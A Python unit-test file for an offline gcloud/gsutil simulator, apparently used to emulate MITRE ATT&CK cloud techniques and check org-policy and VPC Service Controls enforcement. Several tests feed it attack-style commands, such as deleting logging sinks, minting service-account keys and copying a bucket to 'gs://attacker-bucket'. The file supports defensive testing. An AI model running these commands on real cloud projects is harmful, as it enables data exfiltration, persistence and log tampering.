"""Unit tests for scripts/gcp_simulator.py (the offline gcloud/gsutil model)."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

import gcp_simulator as gs
from conftest import read_jsonl


@pytest.fixture
def sim_factory(tmp_path, monkeypatch):
    """Build Simulators that share one state dir / audit log, like the
    successive CLI calls of a single script run."""
    monkeypatch.chdir(tmp_path)
    for var in ("PROJECT_SECURE", "SIM_ACTIVE_PROJECT", "SIM_ACCOUNT", "SIM_PROJECT_NUMBER"):
        monkeypatch.delenv(var, raising=False)
    monkeypatch.setenv("SIM_STATE_DIR", str(tmp_path / "state"))
    monkeypatch.setenv("AUDIT_LOG_FILE", str(tmp_path / "audit.json"))
    monkeypatch.setenv("MITRE_TECHNIQUE", "T9999")
    monkeypatch.setenv("ORG_ID", "555")

    def make() -> gs.Simulator:
        return gs.Simulator()
    return make


@pytest.fixture
def run(sim_factory):
    """run("gcloud compute instances list") -> (exit, stdout, stderr)."""
    def _run(cmdline, tool=None):
        args = cmdline if isinstance(cmdline, list) else __import__("shlex").split(cmdline)
        if tool is None:
            tool, args = args[0], args[1:]
        return sim_factory().run(tool, args)
    return _run


def audit(tmp_path: Path):
    return read_jsonl(tmp_path / "audit.json")


def write_policy(path: Path, constraint: str, rule: dict) -> str:
    path.write_text(json.dumps({"name": f"projects/1234567890/policies/{constraint}", "spec": {"rules": [rule]}}))
    return str(path)


# ---------------------------------------------------------------------------
# Argument parsing
# ---------------------------------------------------------------------------

class TestParsedCommand:
    def test_group_verb_and_operands(self):
        p = gs.ParsedCommand(["compute", "instances", "create", "vm-1", "--zone=us-east1-b", "--project", "p1"])
        assert p.group == ["compute", "instances"]
        assert p.verb == "create"
        assert p.name == "vm-1"
        assert p.flag("zone") == "us-east1-b"
        assert p.flag("project") == "p1"

    def test_beta_and_flags_before_group_are_ignored(self):
        p = gs.ParsedCommand(["beta", "compute", "--project=p", "instances", "create", "i4", "--no-address"])
        assert p.kind == "compute instances"
        assert p.verb == "create" and p.name == "i4"
        assert p.flags["no-address"] == "true"

    def test_boolean_flag_does_not_swallow_next_token(self):
        p = gs.ParsedCommand(["storage", "buckets", "delete", "--quiet", "gs://b"])
        assert p.flags["quiet"] == "true"
        assert p.positionals[-1] == "gs://b"

    def test_no_prefix_flags_are_boolean(self):
        p = gs.ParsedCommand(["compute", "instances", "create", "x", "--no-shielded-secure-boot", "y"])
        assert p.flags["no-shielded-secure-boot"] == "true"
        assert "y" in p.operands

    def test_repeated_flags_and_double_dash(self):
        p = gs.ParsedCommand(["compute", "ssh", "vm", "--metadata=a=1", "--metadata=b=2", "--", "-vvvv", "ls"])
        assert p.flag_values("metadata") == ["a=1", "b=2"]
        assert p.positionals[-2:] == ["-vvvv", "ls"]

    def test_keys_is_a_group_not_a_verb(self):
        p = gs.ParsedCommand(["iam", "service-accounts", "keys", "create", "k.json"])
        assert p.kind == "iam service-accounts keys" and p.verb == "create"

    def test_no_verb(self):
        p = gs.ParsedCommand(["info"])
        assert p.verb is None and p.name is None and p.flag("x") is None


# ---------------------------------------------------------------------------
# Rendering
# ---------------------------------------------------------------------------

class TestRendering:
    ITEM = {"name": "vm", "status": "RUNNING", "networkInterfaces": [{"networkIP": "10.0.0.1"}],
            "disks": [{"source": "https://x/zones/z/disks/boot-disk"}],
            "metadata": {"items": [{"key": "ssh-keys", "value": "u:ssh-rsa AAA"}]}, "flag": True}

    def test_split_format(self):
        assert gs._split_format("value(name, status)") == ("value", ["name", "status"])
        assert gs._split_format("table(name:label=N, zone.basename())") == ("table", ["name", "zone.basename()"])
        assert gs._split_format(None) == ("", [])
        assert gs._split_format("!!weird") == ("!!weird", [])

    def test_lookup_paths(self):
        assert gs._lookup(self.ITEM, "networkInterfaces[0].networkIP") == "10.0.0.1"
        assert gs._lookup(self.ITEM, "disks[0].source.basename()") == "boot-disk"
        assert gs._lookup(self.ITEM, "metadata.items.ssh-keys") == "u:ssh-rsa AAA"
        assert gs._lookup(self.ITEM, "metadata.items.missing") is None
        assert gs._lookup(self.ITEM, "networkInterfaces[5].networkIP") is None
        assert gs._lookup(self.ITEM, "status.deeper") is None
        assert gs._lookup(None, "a") is None

    def test_scalar(self):
        assert gs._scalar(None) == "" and gs._scalar(True) == "True" and gs._scalar(False) == "False"
        assert gs._scalar({"a": 1}) == '{"a": 1}' and gs._scalar(3) == "3"

    def test_value_csv_table_json_yaml_none(self):
        assert gs.render([self.ITEM], "value(name,status)", single=True) == "vm\tRUNNING"
        assert gs.render([self.ITEM], "csv(name,status)", single=True) == "vm,RUNNING"
        assert gs.render([self.ITEM], "table(name)", single=False) == "NAME\nvm"
        assert json.loads(gs.render([self.ITEM], "json", single=True))["name"] == "vm"
        assert json.loads(gs.render([self.ITEM], "json(metadata.items)", single=True)) == {"metadata": self.ITEM["metadata"]}
        assert gs.render([self.ITEM], "none", single=True) == ""
        yaml = gs.render([self.ITEM], None, single=True)
        assert "name: vm" in yaml and "- key: ssh-keys" in yaml
        assert gs.render([self.ITEM, self.ITEM], "yaml(name)", single=False) == "name: vm\n---\nname: vm"
        assert gs.render([{"a": 1}], "value", single=True) == '{"a": 1}'

    def test_yaml_scalars_and_lists(self):
        assert gs._to_yaml(["a", 1]) == "- a\n- 1"
        assert gs._to_yaml("x") == "x"
        assert gs._to_yaml({"empty": []}) == "empty: []"


# ---------------------------------------------------------------------------
# State and audit log
# ---------------------------------------------------------------------------

class TestStateAndAudit:
    def test_state_persists_between_calls(self, run, tmp_path):
        run("gcloud compute instances create vm-1 --zone=us-east1-b")
        code, out, _ = run("gcloud compute instances list --format=value(name)")
        assert code == 0 and out.strip() == "vm-1"
        assert (tmp_path / "state" / "state.json").exists()

    def test_corrupt_state_is_reset(self, run, tmp_path):
        (tmp_path / "state").mkdir()
        (tmp_path / "state" / "state.json").write_text("{not json")
        assert run("gcloud compute instances list")[0] == 0

    def test_without_state_dir(self, monkeypatch, tmp_path):
        monkeypatch.delenv("SIM_STATE_DIR", raising=False)
        monkeypatch.delenv("AUDIT_LOG_FILE", raising=False)
        code, out, _ = gs.Simulator().run("gcloud", ["config", "get-value", "project"])
        assert code == 0 and out.strip() == "mitre-secure"

    def test_audit_entry_fields(self, run, tmp_path):
        run('gcloud logging sinks delete my-sink --project=p1')
        run('gcloud iam service-accounts keys create k.json --iam-account=sa@p.iam.gserviceaccount.com')
        events = audit(tmp_path)
        assert [e["method"] for e in events] == ["google.logging.v2.ConfigServiceV2.DeleteSink",
                                                 "google.iam.admin.v1.CreateServiceAccountKey"]
        assert events[0]["technique"] == "T9999"
        assert events[0]["project"] == "p1"
        assert events[0]["resource"] == "projects/p1/sinks/my-sink"
        assert events[0]["principal"] == gs.SIM_ACCOUNT_DEFAULT
        assert events[0]["status"] == "SUCCESS (SIMULATED)"

    def test_command_with_quotes_is_valid_json(self, run, tmp_path):
        run(["gcloud", "logging", "read", 'protoPayload.methodName="x" AND "quoted\\"value"'])
        assert audit(tmp_path)[0]["command"].startswith("logging read protoPayload")

    def test_local_only_commands_are_not_audited(self, run, tmp_path):
        run("gcloud config get-value project")
        run("gcloud auth list")
        run("gcloud components list")
        assert audit(tmp_path) == []

    @pytest.mark.parametrize("tool,args,method", [
        ("gsutil", ["mb", "gs://b"], "storage.buckets.create"),
        ("gsutil", ["-m", "cp", "a", "gs://b"], "storage.objects.create"),
        ("gsutil", ["version"], "storage.GenericMethod"),
        ("gsutil", [], "storage.GenericMethod"),
        ("bq", ["query", "SELECT 1"], "google.cloud.bigquery.v2.JobService.InsertJob"),
        ("ssh", ["host"], "ssh.session"),
        ("hping3", ["x"], "hping3.exec"),
        ("curl", ["https://identitytoolkit.googleapis.com/v1/accounts:sendVerificationCode?key=k"],
         "google.cloud.identitytoolkit.v1.AuthenticationService.SendVerificationCode"),
        ("curl", ["https://example.com"], "http.request"),
        ("gcloud", ["artifacts", "tags", "add", "x"], "gcloud.artifacts.tags.add"),
        ("gcloud", ["info"], "google.cloud.GenericMethod"),
        ("gcloud", ["beta", "compute", "--project=p", "instances", "create", "i"], "v1.compute.instances.insert"),
    ])
    def test_audit_method_mapping(self, tool, args, method):
        assert gs.Simulator.audit_method(tool, args) == method


# ---------------------------------------------------------------------------
# gcloud: configuration, auth, projects
# ---------------------------------------------------------------------------

class TestGcloudBasics:
    def test_config(self, run, monkeypatch):
        assert run("gcloud config get-value project")[1].strip() == "mitre-secure"
        assert run("gcloud config get-value account")[1].strip() == gs.SIM_ACCOUNT_DEFAULT
        assert run("gcloud config get-value compute/zone")[1] == ""
        sim = gs.Simulator()
        sim.run("gcloud", ["config", "set", "project", "other"])
        assert sim.run("gcloud", ["config", "get-value", "project"])[1].strip() == "other"
        assert run("gcloud config set compute/zone us-east1-b")[0] == 0

    def test_auth(self, run, tmp_path):
        assert run("gcloud auth list")[1].strip() == gs.SIM_ACCOUNT_DEFAULT
        assert run("gcloud auth print-access-token")[1].startswith("ya29.")
        assert run("gcloud auth print-identity-token")[1].startswith("eyJ")
        assert run("gcloud auth revoke")[0] == 0

    def test_activate_service_account_requires_minted_key(self, run, tmp_path):
        code, _, err = run("gcloud auth activate-service-account --key-file missing.json")
        assert code == 1 and "No such file" in err
        (tmp_path / "guess.json").write_text('{"type": "service_account", "private_key": "invalid"}')
        code, _, err = run("gcloud auth activate-service-account sa@x --key-file=guess.json")
        assert code == 1 and "invalid_grant" in err
        (tmp_path / "junk.json").write_text("not json")
        assert run("gcloud auth activate-service-account --key-file=junk.json")[0] == 1
        assert run("gcloud iam service-accounts keys create real.json --iam-account=sa@p")[0] == 0
        assert run("gcloud auth activate-service-account --key-file=real.json")[0] == 0
        assert run("gcloud auth activate-service-account sa@x")[0] == 0
        # Key activation is local to gcloud: no Google API call, no audit log.
        methods = [e["method"] for e in audit(tmp_path)]
        assert not any("auth activate-service-account" in e["command"] for e in audit(tmp_path))
        assert not any(m.startswith("google.login.") for m in methods)

    def test_impersonation_of_deleted_account_fails(self, run):
        run("gcloud iam service-accounts create gone")
        run("gcloud iam service-accounts delete gone@p.iam.gserviceaccount.com")
        code, _, err = run("gcloud auth print-access-token --impersonate-service-account=gone@p.iam.gserviceaccount.com")
        assert code == 1 and "NOT_FOUND" in err
        assert run("gcloud auth print-identity-token --impersonate-service-account=alive@p")[0] == 0

    def test_organizations_and_projects(self, run):
        assert run("gcloud organizations list --format=value(ID)")[1].strip() == "555"
        assert run("gcloud projects describe p1 --format=get(projectNumber)")[1].strip() == gs.SIM_PROJECT_NUMBER_DEFAULT
        run("gcloud projects move p1 --folder=42")
        assert "folder" in run("gcloud projects describe p1 --format=json")[1]
        run("gcloud projects move p2 --organization=555")
        assert '"organization"' in run("gcloud projects describe p2 --format=json")[1]

    def test_scc_and_unknown_auth(self, run):
        assert run("gcloud scc findings list 555 --filter=x")[1] == ""


# ---------------------------------------------------------------------------
# IAM
# ---------------------------------------------------------------------------

class TestIam:
    def test_project_bindings_round_trip(self, run):
        run("gcloud projects add-iam-policy-binding p --member=serviceAccount:a@p --role=roles/viewer")
        run("gcloud projects add-iam-policy-binding p --member=user:b@x --role=roles/viewer")
        run("gcloud projects add-iam-policy-binding p --member=user:b@x --role=roles/viewer")
        policy = json.loads(run("gcloud projects get-iam-policy p --format=json")[1])
        viewer = [b for b in policy["bindings"] if b["role"] == "roles/viewer"][0]
        assert viewer["members"] == ["serviceAccount:a@p", "user:b@x"]
        assert policy["bindings"][0]["role"] == "roles/owner"
        run("gcloud projects remove-iam-policy-binding p --member=serviceAccount:a@p --role=roles/viewer")
        run("gcloud projects remove-iam-policy-binding p --member=user:b@x --role=roles/viewer")
        policy = json.loads(run("gcloud projects get-iam-policy p --format=json")[1])
        assert [b["role"] for b in policy["bindings"]] == ["roles/owner"]

    def test_conditional_binding(self, run):
        run(["gcloud", "projects", "add-iam-policy-binding", "p", "--member=user:c@x", "--role=roles/browser",
             '--condition=expression=request.time < timestamp("2030-01-01T00:00:00Z"),title=T,description=D'])
        run("gcloud projects add-iam-policy-binding p --member=user:d@x --role=roles/browser --condition=None")
        policy = json.loads(run("gcloud projects get-iam-policy p --format=json")[1])
        cond = [b for b in policy["bindings"] if "condition" in b]
        assert cond[0]["condition"]["title"] == "T" and policy["version"] == 3
        assert gs._parse_condition("no-equals-sign") == {"expression": "no-equals-sign"}

    def test_policy_formats(self, run):
        run("gcloud iam service-accounts add-iam-policy-binding sa@p --member=user:u@x --role=roles/iam.serviceAccountTokenCreator")
        assert "u@x" in run("gcloud iam service-accounts get-iam-policy sa@p")[1]
        assert run("gcloud projects get-iam-policy p --format=value(etag)")[1].strip() == "BwSimulated="
        flat = run("gcloud projects get-iam-policy p --flatten=bindings[].members --format=table(bindings.role,bindings.members)")[1]
        assert "roles/owner" in flat

    def test_set_iam_policy_from_file(self, run, tmp_path):
        (tmp_path / "pol.json").write_text(json.dumps({"bindings": [{"role": "roles/x", "members": ["user:z@x"]}]}))
        run("gcloud projects set-iam-policy p pol.json")
        assert "user:z@x" in run("gcloud projects get-iam-policy p --format=json")[1]
        (tmp_path / "bad.json").write_text("nope")
        run("gcloud projects set-iam-policy p bad.json")
        assert "user:z@x" not in run("gcloud projects get-iam-policy p --format=json")[1]

    def test_allowed_policy_member_domains_blocks_public(self, run, tmp_path):
        run(f"gcloud org-policies set-policy {write_policy(tmp_path / 'd.json', 'iam.allowedPolicyMemberDomains', {'values': {'allowedValues': ['C0abc']}})}")
        code, _, err = run("gcloud projects add-iam-policy-binding p --member=allUsers --role=roles/viewer")
        assert code == 1 and "iam.allowedPolicyMemberDomains" in err
        assert audit(tmp_path)[-1]["status"].startswith("DENIED")
        assert run("gcloud projects add-iam-policy-binding p --member=user:a@x --role=roles/viewer")[0] == 0

    def test_public_access_prevention_on_bucket_iam(self, run, tmp_path):
        run(f"gcloud org-policies set-policy {write_policy(tmp_path / 'p.json', 'storage.publicAccessPrevention', {'enforce': True})}")
        assert run("gcloud storage buckets add-iam-policy-binding gs://b --member=allUsers --role=roles/storage.objectViewer")[0] == 1
        assert run("gsutil iam ch allUsers:objectViewer gs://b", )[0] == 1
        assert run("gsutil iam ch user:a@x:objectViewer gs://b")[0] == 0


# ---------------------------------------------------------------------------
# Organization policy enforcement
# ---------------------------------------------------------------------------

class TestOrgPolicies:
    def test_set_describe_list_reset(self, run, tmp_path):
        path = write_policy(tmp_path / "k.json", "iam.disableServiceAccountKeyCreation", {"enforce": True})
        assert '"name"' in run(f"gcloud org-policies set-policy {path}")[1]
        assert json.loads(run("gcloud org-policies describe iam.disableServiceAccountKeyCreation --format=json")[1])["spec"]["rules"][0]["enforce"]
        assert run("gcloud org-policies describe constraints/iam.disableServiceAccountKeyCreation --format=value(spec.rules[0].enforce)")[1].strip() == "True"
        assert "enforce: True" in run("gcloud org-policies describe iam.disableServiceAccountKeyCreation")[1]
        assert "constraints/iam.disableServiceAccountKeyCreation" in run("gcloud org-policies list")[1]
        run("gcloud org-policies reset iam.disableServiceAccountKeyCreation")
        code, _, err = run("gcloud org-policies describe iam.disableServiceAccountKeyCreation")
        assert code == 1 and "NOT_FOUND" in err
        assert run("gcloud org-policies get-effective-policy x")[0] == 0
        run("gcloud beta resource-manager org-policies enable-enforce compute.disableSerialPortAccess --project=p")
        assert run("gcloud compute instances get-serial-port-output vm")[0] == 1
        run("gcloud resource-manager org-policies disable-enforce compute.disableSerialPortAccess --project=p")
        assert run("gcloud compute instances get-serial-port-output vm")[0] == 0

    def test_set_policy_errors(self, run, tmp_path):
        assert run("gcloud org-policies set-policy nope.json")[0] == 1
        (tmp_path / "bad.json").write_text("{")
        assert run("gcloud org-policies set-policy bad.json")[0] == 1
        (tmp_path / "noname.json").write_text("{}")
        assert run("gcloud org-policies set-policy noname.json")[0] == 1

    def test_allowed_values_render(self, run, tmp_path):
        path = write_policy(tmp_path / "l.json", "gcp.resourceLocations",
                            {"values": {"allowedValues": ["in:us-east1-locations"], "deniedValues": ["in:eu-locations"]}})
        run(f"gcloud org-policies set-policy {path}")
        doc = json.loads(run("gcloud org-policies describe gcp.resourceLocations --format=json")[1])
        assert doc["spec"]["rules"][0]["values"]["allowedValues"] == ["in:us-east1-locations"]

    def test_key_creation_blocked(self, run, tmp_path):
        assert run("gcloud iam service-accounts keys create before.json --iam-account=sa@p")[0] == 0
        assert json.loads((tmp_path / "before.json").read_text())["private_key"] == "SIMULATED-NOT-A-REAL-KEY"
        run(f"gcloud org-policies set-policy {write_policy(tmp_path / 'k.json', 'iam.disableServiceAccountKeyCreation', {'enforce': True})}")
        code, _, err = run("gcloud iam service-accounts keys create after.json --iam-account=sa@p")
        assert code == 1 and "iam.disableServiceAccountKeyCreation" in err
        assert not (tmp_path / "after.json").exists()

    @pytest.mark.parametrize("constraint,cmd", [
        ("iam.disableServiceAccountKeyUpload", "gcloud iam service-accounts keys upload k.pem --iam-account=sa@p"),
        ("iam.disableServiceAccountCreation", "gcloud iam service-accounts create new-sa"),
        ("compute.vmCanIpForward", "gcloud compute instances create r --can-ip-forward --no-address"),
        ("iam.workloadIdentityPoolProviders",
         "gcloud iam workload-identity-pools providers create-oidc p --workload-identity-pool=x --issuer-uri=https://evil.example"),
    ])
    def test_boolean_constraints(self, run, tmp_path, constraint, cmd):
        assert run(cmd)[0] == 0
        run(f"gcloud org-policies set-policy {write_policy(tmp_path / 'c.json', constraint, {'enforce': True})}")
        code, _, err = run(cmd)
        assert code == 1 and constraint in err

    def test_workload_identity_allowed_issuers(self, run, tmp_path):
        run(f"gcloud org-policies set-policy {write_policy(tmp_path / 'w.json', 'iam.workloadIdentityPoolProviders', {'values': {'allowedValues': ['https://token.actions.githubusercontent.com']}})}")
        assert run("gcloud iam workload-identity-pools providers create-oidc ok --workload-identity-pool=x --issuer-uri=https://token.actions.githubusercontent.com")[0] == 0
        assert run("gcloud iam workload-identity-pools providers create-saml bad --workload-identity-pool=x --issuer-uri=https://evil")[0] == 1

    def test_external_ip_and_locations(self, run, tmp_path):
        run(f"gcloud org-policies set-policy {write_policy(tmp_path / 'e.json', 'compute.vmExternalIpAccess', {'denyAll': True})}")
        run(f"gcloud org-policies set-policy {write_policy(tmp_path / 'l.json', 'gcp.resourceLocations', {'values': {'allowedValues': ['in:us-west1-locations']}})}")
        code, _, err = run("gcloud compute instances create a --zone=us-central1-a --no-address")
        assert code == 1 and "gcp.resourceLocations" in err
        code, _, err = run("gcloud compute instances create b --zone=us-west1-a")
        assert code == 1 and "compute.vmExternalIpAccess" in err
        assert run("gcloud compute instances create c --zone=us-west1-a --no-address")[0] == 0
        out = run("gcloud compute instances describe c --format=json")[1]
        assert json.loads(out)["networkInterfaces"][0]["accessConfigs"] == []
        assert run("gcloud compute instances create d --no-address")[0] == 0  # no location flag
        assert run("gsutil mb -l europe-west1 gs://eu-bucket")[0] == 1
        assert run("gsutil mb -l us-west1 gs://us-bucket")[0] == 0

    def test_trusted_images(self, run, tmp_path):
        run(f"gcloud org-policies set-policy {write_policy(tmp_path / 't.json', 'compute.trustedImageProjects', {'values': {'allowedValues': ['projects/debian-cloud']}})}")
        assert run("gcloud compute instances create a --image-project=evil-images --no-address")[0] == 1
        assert run("gcloud compute instances create b --image-project=debian-cloud --no-address")[0] == 0

    def test_cloud_nat(self, run, tmp_path):
        run(f"gcloud org-policies set-policy {write_policy(tmp_path / 'n.json', 'compute.restrictCloudNATUsage', {'values': {'allowedValues': ['projects/p/regions/us-central1/subnetworks/default']}})}")
        assert run("gcloud compute routers nats create n --router=r --region us-west1")[0] == 1
        assert run("gcloud compute routers nats create n --router=r --region us-central1")[0] == 0

    def test_serial_port_access(self, run, tmp_path):
        assert run("gcloud compute project-info add-metadata --metadata=serial-port-enable=true")[0] == 0
        run(f"gcloud org-policies set-policy {write_policy(tmp_path / 's.json', 'compute.disableSerialPortAccess', {'enforce': True})}")
        assert run("gcloud compute project-info add-metadata --metadata=serial-port-enable=TRUE")[0] == 1
        assert "serial-port-enable" not in run("gcloud compute project-info describe --format=json")[1]
        assert run("gcloud compute instances get-serial-port-output vm")[0] == 1

    def test_require_os_login(self, run, tmp_path):
        run(f"gcloud org-policies set-policy {write_policy(tmp_path / 'o.json', 'compute.requireOsLogin', {'enforce': True})}")
        assert run("gcloud compute project-info add-metadata --metadata=enable-oslogin=FALSE")[0] == 1
        assert run("gcloud compute instances add-metadata vm --metadata=enable-oslogin=false")[0] == 1
        assert run("gcloud compute project-info add-metadata --metadata=enable-oslogin=TRUE")[0] == 0

    def test_cloud_run_ingress(self, run, tmp_path):
        run(f"gcloud org-policies set-policy {write_policy(tmp_path / 'r.json', 'run.allowedIngress', {'values': {'allowedValues': ['internal']}})}")
        assert run("gcloud run deploy svc --image=x --allow-unauthenticated")[0] == 1
        assert run("gcloud run deploy svc --image=x")[0] == 0


# ---------------------------------------------------------------------------
# Compute & generic resources
# ---------------------------------------------------------------------------

class TestResources:
    def test_lifecycle(self, run):
        run(["gcloud", "compute", "instances", "create", "vm", "--zone=us-east1-b",
             "--metadata=startup-script=echo hi,role=web"])
        assert run("gcloud compute instances describe vm --format=get(status)")[1].strip() == "RUNNING"
        run("gcloud compute instances stop vm")
        assert run("gcloud compute instances describe vm --format=get(status)")[1].strip() == "TERMINATED"
        run("gcloud compute instances start vm")
        run("gcloud compute instances suspend vm")
        assert run("gcloud compute instances describe vm --format=get(status)")[1].strip() == "SUSPENDED"
        run("gcloud compute instances resume vm")
        assert run("gcloud compute instances describe vm --format=value(metadata.items.role)")[1].strip() == "web"
        run("gcloud compute instances remove-metadata vm --keys=role")
        assert run("gcloud compute instances describe vm --format=value(metadata.items.role)")[1].strip() == ""
        run("gcloud compute instances set-machine-type vm --machine-type=n2-standard-64 --zone=z")
        assert run("gcloud compute instances describe vm --format=value(machine-type)")[1].strip() == "n2-standard-64"
        run("gcloud compute instances delete vm")
        code, _, err = run("gcloud compute instances describe vm")
        assert code == 1 and "NOT_FOUND" in err
        assert run("gcloud compute instances stop vm")[0] == 1
        run("gcloud compute instances create vm")  # re-create after delete
        assert run("gcloud compute instances describe vm --format=value(name)")[1].strip() == "vm"

    def test_create_and_update_render(self, run):
        assert json.loads(run("gcloud compute disks create d1 --format=json")[1])["name"] == "d1"
        assert run("gcloud compute disks create")[1] == ""
        assert run("gcloud compute disks describe")[1] == ""
        assert json.loads(run("gcloud compute disks update d1 --labels=a=b --format=json")[1])["labels"] == "a=b"
        assert run("gcloud iam service-accounts disable sa@p --format=value(disabled)")[1].strip() == "True"
        assert run("gcloud iam service-accounts enable sa@p --format=value(disabled)")[1].strip() == "False"
        assert run("gcloud compute instances reset vm")[0] == 0

    def test_metadata_from_file(self, run, tmp_path):
        (tmp_path / "keys.txt").write_text("user:ssh-rsa AAAA")
        run("gcloud compute instances add-metadata vm --metadata-from-file ssh-keys=keys.txt")
        assert "AAAA" in run("gcloud compute instances describe vm --format=json(metadata.items)")[1]
        code, _, err = run("gcloud compute instances add-metadata vm --metadata-from-file x=missing.txt")
        assert code == 1 and "missing.txt" in err

    def test_list_filter_limit_and_defaults(self, run):
        assert run("gcloud compute networks list --format=value(name)")[1].strip() == "mock-network"
        for n in ("a-1", "a-2", "b-1"):
            run(f"gcloud compute images create {n}")
        assert run("gcloud compute images list --filter=name:a- --format=value(name)")[1].split() == ["a-1", "a-2"]
        assert run("gcloud compute images list --filter=name:zzz --format=value(name)")[1] == ""
        assert len(run("gcloud compute images list --limit 1")[1].split()) == 1

    def test_service_accounts(self, run):
        run("gcloud iam service-accounts create attacker --display-name=x")
        email = run("gcloud iam service-accounts list --filter=email:attacker --format=value(email)")[1].strip()
        assert email == "attacker@mitre-secure.iam.gserviceaccount.com"
        run(f"gcloud iam service-accounts delete {email}")
        assert run("gcloud iam service-accounts list --filter=email:attacker --format=value(email)")[1] == ""

    def test_folders(self, run):
        folder = run("gcloud resource-manager folders create --display-name=x --organization=555 --format=value(name)")[1].strip()
        assert folder.startswith("folders/")
        child = run(f"gcloud resource-manager folders create --display-name=y --folder={folder.split('/')[1]} --format=value(parent)")[1].strip()
        assert child == folder
        assert run("gcloud resource-manager folders describe 99 --format=value(name)")[1].strip() == "folders/99"

    def test_project_metadata(self, run):
        run("gcloud compute project-info add-metadata --metadata=enable-oslogin=FALSE,serial-port-enable=true")
        run("gcloud compute project-info add-metadata --metadata=enable-oslogin=TRUE")
        out = run("gcloud compute project-info describe --format=value(commonInstanceMetadata.items.enable-oslogin)")[1]
        assert out.strip() == "TRUE"
        run("gcloud compute project-info remove-metadata --keys=enable-oslogin")
        assert "enable-oslogin" not in run("gcloud compute project-info describe")[1]
        assert run("gcloud compute project-info set-usage-bucket --bucket=x")[0] == 0

    def test_serial_output_replays_startup_script(self, run, tmp_path):
        (tmp_path / "s.sh").write_text('#!/bin/bash\necho "SUCCESS: token"\necho \'Simulation complete.\'\n')
        run("gcloud compute instances create vm --metadata-from-file=startup-script=s.sh")
        out = run("gcloud compute instances get-serial-port-output vm")[1]
        assert "startup-script: SUCCESS: token" in out and "Simulation complete." in out

    def test_access_context_manager(self, run, tmp_path):
        assert run("gcloud access-context-manager policies list --organization=555 --format=value(name)")[1].strip().startswith("accessPolicies/")
        run("gcloud access-context-manager perimeters create P --resources=projects/1 --restricted-services=storage.googleapis.com")
        run("gcloud access-context-manager perimeters delete P")
        assert gs.Simulator().state.data["perimeters"] == []


# ---------------------------------------------------------------------------
# Storage, Pub/Sub, VPC Service Controls
# ---------------------------------------------------------------------------

class TestStorage:
    def test_upload_download_list_cat_rm(self, run, tmp_path):
        (tmp_path / "secret.txt").write_text("TOP SECRET")
        run("gcloud storage buckets create gs://b")
        run("gcloud storage cp secret.txt gs://b/secret.txt")
        assert run("gcloud storage ls gs://b")[1].strip() == "gs://b/secret.txt"
        assert run("gcloud storage cat gs://b/secret.txt")[1].strip() == "TOP SECRET"
        run("gcloud storage cp gs://b/secret.txt out.txt")
        assert (tmp_path / "out.txt").read_text() == "TOP SECRET"
        run("gcloud storage rm gs://b/secret.txt")
        assert run("gcloud storage ls gs://b")[1] == ""
        assert run("gcloud storage cat gs://b/secret.txt")[0] == 1

    def test_errors(self, run):
        assert run("gcloud storage cp gs://none/x local")[0] == 1
        assert run("gcloud storage cp nothing-here gs://b/")[0] == 1
        assert run("gcloud storage cp only-one-arg")[0] == 1
        assert run("gcloud storage cp gs://none/x gs://b/")[0] == 1

    def test_directory_upload_wildcards_and_mv(self, run, tmp_path):
        (tmp_path / "d").mkdir()
        (tmp_path / "d" / "a.json").write_text("A")
        (tmp_path / "d" / "b.txt").write_text("B")
        run("gsutil mb gs://src")
        run("gsutil -m cp -r d gs://src/")
        assert run("gsutil ls gs://src/*.json")[1].strip() == "gs://src/a.json"
        run("gsutil cp gs://src/* gs://dst/")
        assert sorted(run("gsutil ls gs://dst")[1].split()) == ["gs://dst/a.json", "gs://dst/b.txt"]
        (tmp_path / "out").mkdir()
        run("gsutil cp gs://dst/* out")
        assert (tmp_path / "out" / "b.txt").read_text() == "B"
        run("gsutil mv gs://dst/a.json gs://moved/a.json")
        assert run("gsutil ls gs://dst/a.json")[1] == ""
        run("gsutil mv gs://moved/a.json local.json")
        assert (tmp_path / "local.json").read_text() == "A"
        run("gsutil rm -r gs://src")
        assert run("gsutil ls gs://src")[1] == ""
        run("gsutil cp local.json gs://single")
        assert run("gsutil ls gs://single")[1].strip() == "gs://single/local.json"

    def test_bucket_lifecycle_and_listing(self, run, tmp_path):
        run("gsutil mb -p p gs://one")
        run("gcloud storage buckets create gs://two")
        assert run("gsutil ls")[1].split() == ["gs://one/", "gs://two/"]
        assert run("gsutil ls -p p")[1].split() == ["gs://one/", "gs://two/"]
        run("gsutil rb gs://one")
        code, _, err = run("gsutil ls gs://one")
        assert code == 1 and "BucketNotFound" in err
        run("gsutil mb gs://one")
        assert run("gsutil ls gs://one")[0] == 0
        assert run("gsutil ls gs://never-created-external")[0] == 0
        run("gcloud storage buckets delete gs://two")
        assert run("gsutil ls gs://two")[0] == 1

    def test_lifecycle_config(self, run, tmp_path):
        (tmp_path / "lc.json").write_text('{"rule": [{"action": {"type": "Delete"}}]}')
        run("gsutil lifecycle set lc.json gs://b")
        assert "Delete" in run("gsutil lifecycle get gs://b")[1]
        assert run("gsutil lifecycle set missing.json gs://b")[0] == 1

    def test_kms_and_misc(self, run):
        assert "gs-project-accounts" in run("gsutil kms serviceaccount -p p")[1]
        assert run("gsutil versioning set on gs://b")[0] == 0
        assert run("gsutil")[0] == 0

    def test_notifications_and_pubsub(self, run, tmp_path):
        (tmp_path / "f.txt").write_text("x")
        assert run("gcloud pubsub subscriptions pull s --auto-ack")[1].strip() == "[]"
        run("gsutil notification create -f json -t projects/p/topics/t gs://b")
        run("gsutil cp f.txt gs://b/f.txt")
        msgs = json.loads(run("gcloud pubsub subscriptions pull s --limit=1")[1])
        assert msgs[0]["message"]["attributes"]["eventType"] == "OBJECT_FINALIZE"
        run("gcloud pubsub subscriptions pull s --auto-ack")
        assert run("gcloud pubsub subscriptions pull s")[1].strip() == "[]"

    def test_vpc_service_controls_block_exfiltration(self, run, tmp_path):
        (tmp_path / "f.txt").write_text("data")
        run("gsutil mb gs://inside")
        run("gsutil cp f.txt gs://inside/f.txt")
        assert run("gsutil cp -r gs://inside/ gs://attacker-bucket")[0] == 0
        run("gcloud access-context-manager perimeters create P --resources=projects/1 --restricted-services=storage.googleapis.com")
        code, _, err = run("gsutil -m cp -r gs://inside/ gs://attacker-bucket")
        assert code == 1 and "VPC Service Controls" in err
        run("gcloud storage buckets create gs://inside-2")
        assert run("gsutil cp gs://inside/f.txt gs://inside-2/f.txt")[0] == 0


# ---------------------------------------------------------------------------
# logging read, curl, bq
# ---------------------------------------------------------------------------

class TestTelemetryAndTools:
    def test_logging_read_returns_simulated_events(self, run, monkeypatch, tmp_path):
        run("gcloud compute instances create vm --zone=us-east1-b")
